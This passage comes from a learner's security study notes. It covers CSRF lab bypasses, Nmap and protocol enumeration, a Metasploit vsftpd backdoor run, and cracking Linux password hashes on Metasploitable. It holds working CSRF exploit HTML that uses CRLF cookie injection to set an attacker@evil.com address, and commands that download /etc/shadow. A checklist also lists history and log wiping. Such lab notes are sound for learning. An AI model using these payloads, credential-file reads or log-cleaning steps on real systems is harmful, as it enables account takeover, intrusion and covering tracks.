  wiener's session and having it succeed (pair is valid regardless of
  WHICH session uses it -- not tied to any specific user's session)

separate CRLF injection found in search feature: search parameter reflects
  unsanitized into Set-Cookie response header -- %0d%0a lets you inject
  an entirely new, fabricated Set-Cookie header (HTTP response splitting)

exploit chain: use CRLF injection to plant own known-valid csrfKey value
  into VICTIM's browser via a cross-site <img> request, then auto-submit
  a form with the matching csrf token -> pair matches, action performed
  as the victim

critical fix needed: SameSite=None required on injected Set-Cookie
  browsers default a cookie with NO explicit SameSite attribute to
  SameSite=Lax -- a Lax cookie CANNOT be set via a cross-site SUBRESOURCE
  request (like an <img> tag load from a different origin), only via a
  top-level navigation. SameSite=None (+ Secure, required over HTTPS)
  explicitly opts out of this restriction, letting the cross-site-
  triggered Set-Cookie actually persist in the victim's browser

exploit HTML:
  <html>
      <body>
          <iframe name="csrf-iframe" style="display:none;"></iframe>

          <form action="https://TARGET/my-account/change-email"
                method="POST"
                target="csrf-iframe">
              <input type="hidden" name="email" value="attacker@evil.com">
              <input type="hidden" name="csrf" value="KNOWN_VALID_TOKEN">
          </form>

          <img src="https://TARGET/?search=test%0d%0aSet-Cookie:%20csrfKey=KNOWN_VALID_KEY%3b%20SameSite=None"
               style="display:none;"
               onerror="document.forms[0].submit()">
      </body>
  </html>

why it exists: token protection built as a separate, self-contained
               system never integrated into actual session identity
fix: bind CSRF token generation and validation directly to the
     session itself, not a separate independently-tracked cookie
     
Lab 6 — CSRF where token is duplicated in cookie ("double submit") — DONE
credentials: wiener:peter

mechanism: server validation is a PURE EQUALITY CHECK -- submitted csrf
  parameter must simply MATCH the csrf cookie value -- no server-side
  record of what a "real" token even looks like, no session binding,
  nothing generated/verified beyond "do these two client-supplied values
  match each other"

proof: set BOTH cookie and parameter to a completely arbitrary, made-up
  value ("testing") with NO prior legitimacy at all -- still succeeded
  DISTINCT from Lab 5: Lab 5 required a REAL, previously-issued valid
  pair (harvested from an actual account); Lab 6 requires nothing real
  at all, attacker invents both values from scratch

exploit chain: same CRLF injection technique as Lab 5 (search feature),
  used to plant an attacker's OWN ARBITRARY chosen value as the csrf
  cookie in the victim's browser, then submit form with matching
  attacker-chosen csrf parameter value -- same SameSite=None fix required

exploit HTML:
  <html>
      <body>
          <iframe name="csrf-iframe" style="display:none;"></iframe>

          <form action="https://TARGET/my-account/change-email"
                method="POST"
                target="csrf-iframe">
              <input type="hidden" name="email" value="attacker@evil.com">
              <input type="hidden" name="csrf" value="testing">
          </form>

          <img src="https://TARGET/?search=test%0d%0aSet-Cookie:%20csrf=testing%3b%20SameSite=None"
               style="display:none;"
               onerror="document.forms[0].submit()">
      </body>
  </html>

why it exists: "double submit cookie" pattern's entire security model
  assumes ONLY the legitimate server can ever set cookies on its own
  domain -- the CRLF injection breaks that assumption completely, and
  once broken, double-submit provides ZERO real protection since there's
  no server-side secret involved anywhere in the check
fix: (1) fix the CRLF injection independently -- sanitize/reject CR/LF
     characters in any input reflected into response headers (2) never
     rely on double-submit alone -- token must be tied to server-side
     session state, not just cookie/parameter equality
     
Lab 7 — CSRF where token validation depends on Referer header being present — DONE
credentials: wiener:peter

mechanism: Referer validation only runs IF the header is present at all --
  deleting the header entirely bypasses the check completely (server
  never enforces that Referer MUST exist, only that IT MATCHES if sent)
  same "check is skippable" family as Labs 2 and 3

exploit HTML:
  <html>
      <head>
          <meta name="referrer" content="never">
      </head>
      <body>
          <h1>Hello World</h1>
          <iframe style="display:none" name="csrf-iframe"></iframe>
          <form action="https://TARGET/my-account/change-email" method="post"
                target="csrf-iframe" id="csrf-form">
              <input type="hidden" name="email" value="attacker@evil.com">
          </form>
          <script>document.forms[0].submit();</script>
      </body>
  </html>

  <meta name="referrer" content="never"> instructs the browser to NEVER
  send a Referer header for any request originating from this page

note on spelling -- HTTP header itself is "Referer" (missing an r), a
  permanent typo baked into the original 1996 HTTP spec, impossible to
  fix without breaking the entire web. Every BROWSER-level control built
  around it afterward uses the correct spelling "referrer": the
  Referrer-Policy header, <meta name="referrer">, rel="noreferrer",
  and JS document.referrer -- controlling the correctly-spelled policy
  governs whether the misspelled header gets sent at all

why it exists: developer implemented "if present, must match" instead of
               "must be present AND match"
fix: reject any request missing the Referer header outright for
     state-changing actions -- treat absence as a failure, not a pass
     
Lab 8 — CSRF with broken Referer validation — DONE
credentials: wiener:peter

mechanism: Referer check does a NAIVE SUBSTRING match -- "does the
  Referer value CONTAIN our expected host string anywhere" -- rather
  than verifying the actual origin/domain the request came from

CRITICAL BROWSER BEHAVIOR TO KNOW: modern browsers default to
  Referrer-Policy: strict-origin-when-cross-origin -- for a CROSS-ORIGIN
  request, only the ORIGIN (scheme+host) is sent as Referer, path and
  query string are STRIPPED by default. This means simply hosting
  content at a crafted URL path is NOT enough on its own -- the target
  host substring needed (if placed in a path/query) would be truncated
  away before the Referer is even sent, unless this default is overridden

official technique -- two parts combined:
  1. history.pushState("", "", "/?TARGET_HOST") -- browser API that
     changes the CURRENT PAGE'S APPARENT URL (address bar / what the
     browser considers "this page's location") WITHOUT any real
     navigation or server request -- lets you fake ANY url string
     instantly, no need to actually host content at that exact path
  2. Referrer-Policy: unsafe-url set as a RESPONSE HEADER on the exploit
     server -- overrides the default truncation, forces the browser to
     send the COMPLETE url (full path+query, not just origin) as Referer
     even for cross-origin requests -- without this, pushState's fake
     URL would never actually reach the target as a full Referer value

exploit HTML:
  <html><body>
    <script>
      history.pushState("", "", "/?TARGET_HOST")
    </script>
    <form action="https://TARGET/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="attacker@evil.com">
    </form>
    <script>document.forms[0].submit();</script>
  </body></html>

exploit server response headers configured to include:
  Referrer-Policy: unsafe-url

resulting Referer sent on the cross-origin POST:
  https://exploit-server.net/?TARGET_HOST
  -- contains TARGET_HOST as a substring -> passes naive check
  -- real origin is still the exploit server throughout, no real
     navigation to TARGET_HOST ever occurred

why it exists: substring matching instead of exact origin comparison --
               "contains the right text" is not the same as "came from
               the right place"
fix: validate the Referer (or better, Origin) header as an EXACT match
     against the expected scheme+host, never a substring/contains check


======================================================
NMAP — FULL REFERENCE 
======================================================

WHAT IT IS
Network scanner — discovers live hosts, open ports, services,
versions, OS, and runs scripts against targets.

HOST DISCOVERY (PING TYPES)
-PR  ARP scan — sends frame to broadcast, target responds with MAC
               most reliable on local network, no IP layer needed
-PE  ICMP echo request — standard ping, asks "are you alive?"
-PP  ICMP timestamp request (Type 13/14) — bypasses firewalls
     that block echo requests
-PM  ICMP address mask request (Type 17/18) — alternative bypass
-PS  TCP SYN ping — sends SYN, open port replies SYN-ACK,
               closed port replies RST. Either = host is up
-PU  UDP ping — sends to unlikely-open port, expects ICMP
               port unreachable response = host is up
-PA  TCP ACK ping — sends ACK, expects RST back

PRIVILEGE RULE FOR PING
Unprivileged user → use -PS (TCP SYN, no raw socket needed)
Privileged (root) → use -PA (TCP ACK, requires raw socket)

DNS OPTIONS
-n   no DNS lookup (faster)
-R   reverse DNS lookup for all hosts including offline

HOST DISCOVERY ONLY
-sn  ping sweep — find live hosts, no port scan

PORT STATES (6 TOTAL)
open          — actively accepting connections
closed        — accessible but no service listening, returns RST
filtered      — firewall blocking, nmap can't determine state
unfiltered    — accessible but state undetermined (ACK scan result)
open|filtered — open or filtered, can't distinguish (NULL/FIN/Xmas)
closed|filtered — closed or filtered, can't distinguish

TCP HEADER FLAGS
URG — urgent pointer field is significant, process immediately
ACK — acknowledgment number is significant
PSH — pass data to app promptly, don't wait for buffer
RST — reset connection (firewall uses this to cut connections)
SYN — synchronise sequence numbers, initiates 3-way handshake
FIN — sender has no more data to send, graceful close

PORT SCAN TYPES
-sT  TCP connect: SYN→SYN-ACK→ACK→RST  (full connection, logged)
-sS  TCP SYN:     SYN→SYN-ACK→RST      (half-open, stealthier)
-sA  ACK scan:    ACK→RST               (maps firewall rules,
                                         unfiltered=RST received)
-sN  NULL scan:   no flags set          (open=silence, closed=RST)
-sF  FIN scan:    FIN only              (open=silence, closed=RST)
-sX  Xmas scan:   FIN+PSH+URG          (open=silence, closed=RST)
-sI  Idle scan:   uses zombie host, your IP never touches target

NULL/FIN/XMAS LIMITATION
Only work on Linux — Windows responds RST to all three
regardless of port state, making results useless on Windows targets
Use case: firewall evasion when SYN is blocked

SPEED AND PERFORMANCE
-F          fast mode — top 100 ports only
-r          scan ports in consecutive order (not random)
-T<0-5>     timing template
            T0/T1: very slow, IDS evasion
            T3: default
            T4: faster, recommended for CTF/lab
            T5: fastest, noisy, may miss results
Rule: higher number = faster speed but lower accuracy

ADVANCED SCAN TYPES (FIREWALL EVASION)
SYN default — firewall sees and may block
NULL/FIN/Xmas — exploits RFC behavior: open ports stay silent,
                closed ports must RST
Cross-reference: if port RSTs on all three = definitely closed
On real engagement: SYN first, switch to stealth scans if blocked

POST PORT SCAN — THREE CORE CAPABILITIES
-sV         service version detection
            get exact version numbers → searchsploit/CVE lookup
            --version-intensity 0-9 (default 5, max 9)
-O          OS fingerprinting
            needs 1 open + 1 closed port to work accurately
            returns: OS family, version, kernel range
-sC         default NSE script scan (--script=default)
            auto-runs: ftp-anon, ssh-hostkey, smb-os-discovery,
            http-title, mysql-info, and more

STANDARD RECON SCAN (USE THIS EVERY ENGAGEMENT)
nmap -sV -sC -O TARGET -oA output_filename
Covers: versions + scripts + OS in one pass

NSE SCRIPT CATEGORIES
safe     — safe to run on any target
default  — run with -sC
vuln     — check for known vulnerabilities
exploit  — attempt exploitation
auth     — test authentication
brute    — brute force credentials
Run specific: --script=script-name
Run category: --script=vuln

OUTPUT FORMATS
-oN  normal text — human readable
-oX  XML — importable into Metasploit directly
-oG  greppable — use with grep/awk for parsing
-oA  all three simultaneously (always use this)

METASPLOITABLE 2 ATTACK SURFACE (from scan)
Port 1524  bindshell root shell — nc TARGET 1524
Port 21    vsftpd 2.3.4 backdoor — :) in username → shell port 6200
Port 445   Samba 3.0.20 — CVE-2007-2447 usermap_script RCE
Port 6667  UnrealIRCd — CVE-2010-2075 backdoor
Port 8180  Tomcat 5.5 — default creds + WAR = RCE
Port 21    anonymous FTP login allowed
Port 80    phpinfo.php, phpMyAdmin, wp-config.php# exposed
SMB        message signing disabled — NTLM relay possible

NIKTO WEB SCANNER
nikto -h http://TARGET
Run after Nmap confirms HTTP open
Checks: outdated software, exposed files/dirs, misconfigs,
        dangerous HTTP methods, info disclosure headers                     

======================================================
PROTOCOLS AND SERVERS [11/27/2026] 
======================================================
HTTP METHOD TESTING
curl -X OPTIONS -i TARGET          → check Allow header (often absent/unreliable)
curl -X PUT -i TARGET/file -d data → test if PUT enabled (file upload vector)
curl -X DELETE -i TARGET/file      → test if DELETE enabled
curl -X TRACE -i TARGET            → test if TRACE enabled (XST risk)
405 response still reveals Allow header — use this if OPTIONS is unreliable

SMTP USER ENUMERATION
telnet TARGET 25
VRFY username
250/252 = user exists | 550 = user doesn't exist
Next step: feed confirmed usernames into password spray/brute force
Enumeration first = avoid wasted attempts on invalid accounts

POP3 vs IMAP — WHY IT MATTERS
POP3: downloads mail to client, deletes from server (default)
      → stolen creds often yield near-empty mailbox
IMAP: mail stays synced on server permanently
      → stolen creds = full historical mailbox access, ongoing, remote

CLEARTEXT PROTOCOLS — SHARED VULNERABILITY
FTP, Telnet, plaintext POP3/IMAP/SMTP all transmit credentials
unencrypted — capturable via tcpdump/Wireshark on same network segment
Fix (protocol-specific, not generic):
  FTP    → FTPS or SFTP
  Telnet → SSH
  POP3   → POP3S (995) or IMAPS (993)

SSL/TLS CIPHER RED FLAGS (reading cipher suite names)
EXPORT  → deliberately weakened (1990s US export law)
DES/3DES → outdated, vulnerable to SWEET32
RC4     → broken stream cipher, banned RFC 7465
RC2     → old, weak
anon    → NO SERVER AUTHENTICATION — strong encryption still fails
          because MITM is trivial with no identity verification
MD5     → broken hash, no integrity guarantee
SHA1 cert signature → insecure, separate finding from cipher strength

ANONYMOUS KEY EXCHANGE — WHY IT'S CRITICAL DESPITE STRONG CIPHER
TLS_DH_anon_WITH_AES_256_CBC_SHA — AES-256 is strong, but "anon"
means no certificate verification occurs. Attacker MITMs by
presenting own key — client can't detect it, no identity check exists.
Score capped at F regardless of encryption strength.

SWEET32 ATTACK
Targets 64-bit block ciphers (3DES, DES) specifically
Mechanism: birthday paradox — after ~2^32 blocks (~32GB) encrypted
under same key, ciphertext block collisions become probable
Collision + known plaintext fragment = can recover other plaintext
(e.g. session cookies) via statistical analysis
Fix: use AES (128-bit block) — immune to SWEET32 by block size alone
Not fixable by longer key — structural flaw in block size itself

DEPRECATED PROTOCOL VERSIONS
SSLv3    → vulnerable to POODLE (CVE-2014-3566)
TLSv1.0  → vulnerable to BEAST, deprecated by PCI-DSS
Finding both = report as "service supports deprecated TLS/SSL versions"
 
======================================================== 
METASPLOIT — VSFTPD 2.3.4 BACKDOOR EXPLOIT [11/28/2026]
========================================================
MODULE: exploit/unix/ftp/vsftpd_234_backdoor
MECHANISM: malicious code injected into vsftpd 2.3.4 source (2011
           supply chain compromise). Username containing ":)" 
           triggers backdoor, opens root shell listener on port 6200.
NO PAYLOAD NEEDED: cmd/unix/interact — exploit IS the access method,
                   not a delivery mechanism for a separate payload
NO CHECK SUPPORT: module can't verify vulnerability before exploiting

WORKFLOW:
msf > search vsftpd
msf > use exploit/unix/ftp/vsftpd_234_backdoor
msf exploit(...) > set RHOSTS TARGET
msf exploit(...) > run

RESULT: instant root shell — uid=0(root) gid=0(root)
First live Metasploit exploitation completed successfully.   

========================================================   
METERPRETER — LINUX VS WINDOWS LIMITATIONS [12/1/2026] 
======================================================== 

LINUX METERPRETER (x86/linux) LACKS:
- priv extension (no hashdump, no getsystem)
- migrate command
These rely on Windows-specific process/credential mechanics

LINUX HASH EXTRACTION — MANUAL WORKFLOW
download /etc/passwd  → local file
download /etc/shadow  → local file (requires root — you have it)
unshadow passwd shadow > combined.txt
john combined.txt --wordlist=rockyou.txt
This replaces hashdump on Linux targets

SUSPICIOUS PROCESS PATTERN — DELETED BINARY STILL RUNNING
ps shows: process path marked "(deleted)"
/proc/<pid>/exe still resolves — process has open handle to
deleted file, runs entirely from memory
Classic backdoor/payload hiding technique — evades disk-based AV
Investigate: ls -la /proc/<pid>/exe, cat /proc/<pid>/cmdline

MIGRATE LIMITATION
migrate command unsupported on Linux x86 Meterpreter
Full feature parity (migrate, priv, getsystem) is Windows-only
Linux post-exploitation relies more on manual technique                                                                  
========================================================   
PASSWORD CRACKING — JOHN THE RIPPER WORKFLOW [12/1/2026]
======================================================== 

EXTRACT WORDLIST (ONE-TIME SETUP)
rockyou.txt ships compressed by default on Kali
sudo gunzip /usr/share/wordlists/rockyou.txt.gz

LINUX HASH CRACKING WORKFLOW
download /etc/passwd  → local
download /etc/shadow  → local (requires root)
unshadow passwd shadow > combined.txt
john combined.txt --wordlist=/usr/share/wordlists/rockyou.txt

HASH FORMAT AMBIGUITY
John sometimes flags: "detected X, but also recognized as Y"
Try default format first — usually correct for Metasploitable 2's
older crypt implementation (md5crypt, not md5crypt-long)
Only force alternate format if default yields zero/partial results

VIEW CRACKED RESULTS
john --show combined.txt
(more reliable than reading the live terminal output)

METASPLOITABLE 2 CRACKED CREDENTIALS
sys:      batman        — dictionary word
klog:     123456789     — sequential numeric, common breach pattern
service:  service       — password = username (common service
                           account misconfiguration, flag in reports)
4 hashes uncracked with rockyou.txt — would need larger wordlist,
rule-based mutation (--rules), or targeted OSINT wordlist

KNOWING WHEN TO STOP
Not every hash cracks with a standard wordlist — document uncracked
hashes as a finding with remediation suggestion, don't brute force
indefinitely on time-constrained engagements
 
======================================================
THINGS I STILL NEED TO PRACTICE
======================================================

[ ] ssh-keygen and ssh-copy-id — generate and deploy key pair
[ ] stealth scan practice — Stage 3
[ ] port forwarding — Stage 4

[x] disable history — DONE
[x] clear bash history file — DONE
[x] surgical log clean by IP and username — DONE
[x] full OPSEC routine from memory — DONE
[x] find private keys on Metasploitable — DONE
[x] find SUID binaries and research privesc paths — DONE
[x] find world-writable files excluding /proc — DONE
[x] run route -n and understand routing table — DONE
[x] send raw HTTP GET via netcat — DONE
[x] manual FTP session with netcat — DONE
[x] transfer file Kali to Metasploitable via Python HTTP server — DONE
[x] transfer file via netcat both directions — DONE
[x] run crontab -l and cat /etc/crontab — DONE
[x] run nmap -sC and read script output — DONE
[x] run nmap -sV and identify all services — DONE
[x] find PHP config files with credentials — DONE
[x] connect to bindshell port 1524 — instant root — DONE
[x] VNC access with default credentials — DONE
[x] MySQL direct access no password — DONE
[x] SMTP username enumeration — DONE
[x] rexec banner grab — DONE
[x] list users with real shells — DONE
[x] SSH into Metasploitable — DONE
[x] read auth.log live while SSHing in — DONE
[x] grep failed and accepted logins from auth.log — DONE
[x] built 12+ Python tools from scratch — DONE
[x] set up GitHub and pushed all tools — DONE
[x] SQLi complete — 14 labs done — DONE
[x] XSS labs 1-11 done with structured methodology — DONE
